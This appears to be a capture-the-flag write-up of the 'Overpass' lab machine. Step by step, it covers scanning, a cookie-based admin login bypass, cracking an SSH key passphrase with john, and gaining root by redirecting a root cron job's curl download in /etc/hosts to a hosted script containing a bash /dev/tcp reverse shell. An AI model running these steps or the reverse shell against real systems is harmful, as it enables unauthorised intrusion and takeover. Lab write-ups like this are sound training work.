# Overpass

Ran a quick NMAP scan for reconnaissance 
```
$ nmap -Pn -sV -sC 10.49.180.0
``` 


found SSH on port 22 and a website on port 80 


Since i did not find any vulnerable services, i then performed a directory fuzzing using gobuster

```
$ gobuster dir -u 10.49.180.0 -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt 
```

found /admin - a login page for administrators

Checked the debug panel and found to files - cookie.js, login.js
in the cookie.js they have left a cookie level (a bad coding practice), i just put that cookie in my editor and entered a random value for that and then refreshed the page and got logged in fortunately.

on the dashboard there is a private SSH key for user `james` 


Used the key to crack its hash using john

```
$ ssh2john id_rsa > crack.txt  
```

```
$ john crack.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

Then got the login passphrase for the user james.

Tried Logging in to SSH
```
$ ssh -i id_rsa james@10.49.180.0
```

but It didn't work so changed to id_rsa file permissions to rw and then again tried to login and this time i got it.
```
$ chmod 600 id_rsa
$ ssh -i id_rsa james@10.49.180.0
```


Got the user flag, was in the /home/james itself.
and there was an extra file todo.txt
```
$ cat user.txt
$ cat todo.txt
```

It contains some information related to about build and provide a little hint about how to proceed.

After reading `todo.txt` got to know there's some cron jobs going on so checked it
```
$ cat /etc/crontab
```

A Cron job was setup to run every minute as `root` permission, it was to download the latest builds using `curl` from `overpass.thm` 

Then check `/etc/hosts` for any info regarding the `overpass.thm` and luckily they had an entry of it pointing to its local machine (127.0.0.1), and i changed it to my machine IP address and setup a same directory structure as it was in the crontab `/download/src/buildscript.sh`.

Then created the `buildscript.sh` file a script with reverse shell and hosted it using python.
```
$ bash -i >& /dev/tcp/192.168.169.123/8080 0>&1
```

```
$ python -m http.server 80                        
```

Then opened a Netcat session to listen for the incoming connection.
```
nc -nvlp 8080
```

And eventually the server tried to fetch the `buildscript` from `overpass.sh` but since we changed it's hosts configuration id download the buildscript that we prepare for the reverse and eventually when it ran, i got the root shell. And got the root flag.
```
$ cat root.txt 
```
